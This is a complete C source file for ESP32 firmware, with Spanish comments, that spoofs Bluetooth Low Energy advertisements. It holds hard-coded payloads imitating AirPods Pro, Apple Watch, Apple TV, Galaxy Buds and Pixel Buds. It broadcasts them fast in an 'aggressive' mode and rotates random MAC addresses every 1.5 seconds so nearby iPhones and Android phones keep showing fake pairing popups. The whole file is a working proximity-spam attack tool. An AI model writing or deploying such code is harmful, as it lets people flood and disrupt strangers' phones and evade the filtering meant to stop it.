#include "ble_spoofer.h"
#include <string.h>
#include "host/ble_hs.h"
#include "host/ble_gap.h"
#include "esp_log.h"
#include "esp_timer.h"
#include "esp_err.h"

static const char *TAG = "BLE_SPOOF";

// 1. Apple AirPods Pro (31 bytes exactos)
static const uint8_t PAYLOAD_AIRPODS[] = {
    0x02, 0x01, 0x06, 0x1B, 0xFF, 0x4C, 0x00, 0x07, 0x16, 0x07, 0x0E, 
    0x20, 0x75, 0xAA, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

// 2. Apple Watch (Nearby Action, Action 0x05: Watch Setup)
static const uint8_t PAYLOAD_APPLE_WATCH[] = {
    0x02, 0x01, 0x06, 0x16, 0xFF, 0x4C, 0x00,
    0x04, 0x04, 0x2A, 0x00, 0x00, 0x00,
    0x0F, 0x05, 0xC1, 0x01, 0x60, 0x4C, 0x95, 0x00, 0x00, 0x10, 
    0x00, 0x00, 0x00
};

// 3. Apple TV (Nearby Action, Action 0x01: TV Tap-To-Setup)
static const uint8_t PAYLOAD_APPLE_TV[] = {
    0x02, 0x01, 0x06, 0x16, 0xFF, 0x4C, 0x00,
    0x04, 0x04, 0x2A, 0x00, 0x00, 0x00,
    0x0F, 0x01, 0xC1, 0x01, 0x60, 0x4C, 0x95, 0x00, 0x00, 0x10, 
    0x00, 0x00, 0x00
};

// 4. Samsung Galaxy Buds Live
static const uint8_t PAYLOAD_SAMSUNG_BUDS[] = {
    0x02, 0x01, 0x06, 0x0F, 0xFF, 0x75, 0x00, 0x42, 0x09, 0x81, 0x02, 
    0x14, 0x15, 0x03, 0x21, 0x01, 0x09, 0x00, 0x00
};

// 5. Google Pixel Buds A-Series
static const uint8_t PAYLOAD_GOOGLE_PAIR[] = {
    0x02, 0x01, 0x06, 0x06, 0x16, 0x2C, 0xFE, 0x71, 0x01, 0x00, 0x00, 0x00
};

typedef struct {
    ble_spoof_info_t  info;
    const uint8_t    *payload;
    uint8_t           payload_len;
} perfil_entry_t;

static const perfil_entry_t PERFILES[BLE_SPOOF_TOTAL] = {
    [BLE_SPOOF_AIRPODS] = {
        .info        = { "AIRPODS PRO",  "Popup AirPods en iPhone",  "iOS",     sizeof(PAYLOAD_AIRPODS) },
        .payload     = PAYLOAD_AIRPODS,
        .payload_len = sizeof(PAYLOAD_AIRPODS),
    },
    [BLE_SPOOF_APPLE_WATCH] = {
        .info        = { "APPLE WATCH",  "Popup Watch en iPhone",    "iOS",     sizeof(PAYLOAD_APPLE_WATCH) },
        .payload     = PAYLOAD_APPLE_WATCH,
        .payload_len = sizeof(PAYLOAD_APPLE_WATCH),
    },
    [BLE_SPOOF_APPLE_TV] = {
        .info        = { "APPLE TV",     "Popup AppleTV en iPhone",  "iOS",     sizeof(PAYLOAD_APPLE_TV) },
        .payload     = PAYLOAD_APPLE_TV,
        .payload_len = sizeof(PAYLOAD_APPLE_TV),
    },
    [BLE_SPOOF_SAMSUNG_BUDS] = {
        .info        = { "GALAXY BUDS",  "Fast Pair en Samsung",     "Samsung", sizeof(PAYLOAD_SAMSUNG_BUDS) },
        .payload     = PAYLOAD_SAMSUNG_BUDS,
        .payload_len = sizeof(PAYLOAD_SAMSUNG_BUDS),
    },
    [BLE_SPOOF_GOOGLE_PAIR] = {
        .info        = { "PIXEL BUDS",   "Fast Pair en Android",     "Android", sizeof(PAYLOAD_GOOGLE_PAIR) },
        .payload     = PAYLOAD_GOOGLE_PAIR,
        .payload_len = sizeof(PAYLOAD_GOOGLE_PAIR),
    },
};

static bool               s_activo       = false;
static ble_spoof_perfil_t s_perfil       = BLE_SPOOF_AIRPODS;
static uint32_t           s_inicio_ms    = 0;
static uint32_t           s_itvl_ms      = 100;
static esp_timer_handle_t s_rot_timer    = NULL;

static void rotacion_identidad_cb(void *arg) {
    if (!s_activo) return;

    ble_gap_adv_stop();

    ble_addr_t new_addr;
    if (ble_hs_id_gen_rnd(1, &new_addr) == 0) {
        // Dirección aleatoria ESTÁTICA (Core Spec Vol 6, Part B, 1.3.2.1): los dos bits
        // más significativos deben ser 11 (0xC0-0xFF). Forzamos 0xF0 por margen; es lo
        // que hace que iOS la acepte como dirección válida, no un filtro propio de Apple.
        new_addr.val[5] = (new_addr.val[5] & 0x0F) | 0xF0;
        ble_hs_id_set_rnd(new_addr.val);
        
        // LOG DE DIAGNOSTICO: Ver la MAC que se genera
        ESP_LOGI(TAG, "Nueva MAC generada: %02X:%02X:%02X:%02X:%02X:%02X",
                 new_addr.val[5], new_addr.val[4], new_addr.val[3],
                 new_addr.val[2], new_addr.val[1], new_addr.val[0]);
    }

    const perfil_entry_t *p = &PERFILES[s_perfil];
    ble_gap_adv_set_data(p->payload, p->payload_len);
    
    uint16_t itvl = (s_itvl_ms == 20) ? BLE_SPOOF_ITVL_AGRESIVO : BLE_SPOOF_ITVL_NORMAL;
    struct ble_gap_adv_params params = {
        .conn_mode    = BLE_GAP_CONN_MODE_NON,
        .disc_mode    = BLE_GAP_DISC_MODE_GEN,
        .itvl_min     = itvl,
        .itvl_max     = itvl,
        .channel_map  = 0x07,
    };
    ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, &params, NULL, NULL);
}

const ble_spoof_info_t *ble_spoofer_info(ble_spoof_perfil_t perfil) {
    if (perfil >= BLE_SPOOF_TOTAL) return NULL;
    return &PERFILES[perfil].info;
}

bool ble_spoofer_iniciar(ble_spoof_perfil_t perfil, bool agresivo) {
    if (s_activo) ble_spoofer_detener();
    if (perfil >= BLE_SPOOF_TOTAL) return false;

    const perfil_entry_t *p = &PERFILES[perfil];
    int rc;

    ble_addr_t rnd_addr;
    uint8_t addr_type = BLE_OWN_ADDR_RANDOM;
    
    rc = ble_hs_id_gen_rnd(1, &rnd_addr);
    if (rc == 0) {
        // Dirección aleatoria ESTÁTICA (Core Spec Vol 6, Part B, 1.3.2.1): los dos bits
        // más significativos deben ser 11 (0xC0-0xFF). Forzamos 0xF0 por margen; es lo
        // que hace que iOS la acepte como dirección válida, no un filtro propio de Apple.
        rnd_addr.val[5] = (rnd_addr.val[5] & 0x0F) | 0xF0;
        rc = ble_hs_id_set_rnd(rnd_addr.val);
        if (rc != 0) {
            addr_type = BLE_OWN_ADDR_PUBLIC;
        }
    } else {
        addr_type = BLE_OWN_ADDR_PUBLIC;
    }

    if (p->payload_len > 31) {
        ESP_LOGE(TAG, "Payload demasiado largo: %d bytes", p->payload_len);
        return false;
    }

    // LOG DE DIAGNOSTICO: Esto te saldra al pulsar el boton
    ESP_LOGW(TAG, "=== INICIANDO SPOOFER: %s ===", p->info.nombre);
    ESP_LOG_BUFFER_HEX(TAG, p->payload, p->payload_len);

    rc = ble_gap_adv_set_data(p->payload, p->payload_len);
    if (rc != 0) {
        ESP_LOGE(TAG, "ble_gap_adv_set_data FALLÓ rc=%d", rc);
        return false;
    }

    uint16_t itvl = agresivo ? BLE_SPOOF_ITVL_AGRESIVO : BLE_SPOOF_ITVL_NORMAL;
    s_itvl_ms     = agresivo ? 20 : 100;

    struct ble_gap_adv_params params = {
        .conn_mode    = BLE_GAP_CONN_MODE_NON,
        .disc_mode    = BLE_GAP_DISC_MODE_GEN,
        .itvl_min     = itvl,
        .itvl_max     = itvl,
        .channel_map  = 0x07,
    };

    rc = ble_gap_adv_start(addr_type, NULL, BLE_HS_FOREVER, &params, NULL, NULL);
    if (rc != 0) {
        ESP_LOGE(TAG, "ble_gap_adv_start FALLÓ rc=%d", rc);
        return false;
    }

    s_activo    = true;
    s_perfil    = perfil;
    s_inicio_ms = (uint32_t)(esp_timer_get_time() / 1000);

    if (s_rot_timer == NULL) {
        esp_timer_create_args_t timer_args = {
            .callback = &rotacion_identidad_cb,
            .name = "ble_rot_timer"
        };
        esp_timer_create(&timer_args, &s_rot_timer);
    }
    
    esp_timer_start_periodic(s_rot_timer, 1500000); 

    ESP_LOGI(TAG, "Spoofer activo: %s itvl=%dms", p->info.nombre, (int)s_itvl_ms);
    return true;
}

void ble_spoofer_detener(void) {
    if (!s_activo) return;
    if (s_rot_timer != NULL) {
        esp_timer_stop(s_rot_timer);
    }
    ble_gap_adv_stop();
    s_activo = false;
    ESP_LOGI(TAG, "Spoofer detenido.");
}

bool ble_spoofer_activo(void) { return s_activo; }
ble_spoof_perfil_t ble_spoofer_perfil_actual(void) { return s_perfil; }

uint32_t ble_spoofer_beacons_emitidos(void) {
    if (!s_activo || s_itvl_ms == 0) return 0;
    uint32_t elapsed = (uint32_t)(esp_timer_get_time() / 1000) - s_inicio_ms;
    return elapsed / s_itvl_ms;
}
